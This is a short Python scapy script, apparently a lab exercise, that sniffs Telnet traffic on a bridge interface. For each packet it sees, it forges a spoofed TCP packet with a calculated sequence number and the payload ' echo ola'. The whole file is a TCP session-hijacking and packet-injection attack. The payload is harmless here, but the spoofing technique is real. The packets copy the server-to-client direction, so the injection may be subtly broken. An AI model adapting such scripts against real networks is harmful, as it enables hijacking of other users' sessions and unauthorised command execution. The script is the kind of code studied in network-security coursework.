#!/usr/bin/env python3
from scapy.all import *

IFACE = "br-ca77c0a9c3f2"

def tcp_observe(pkt):
    if pkt.haslayer(TCP) and pkt[TCP].sport == 23:

        ip = IP(src=pkt[IP].src, dst=pkt[IP].dst)
        tcp = TCP(
            sport=pkt[TCP].sport,
            dport=pkt[TCP].dport,
            flags="A",
            seq=pkt[TCP].seq + len(pkt[TCP].payload),
            ack=pkt[TCP].ack
        )
        data = b" echo ola\r\n"
        pkt_out = ip / tcp / data

        send(pkt_out, iface=IFACE, verbose=0)

sniff(iface=IFACE, filter="tcp port 23", prn=tcp_observe)
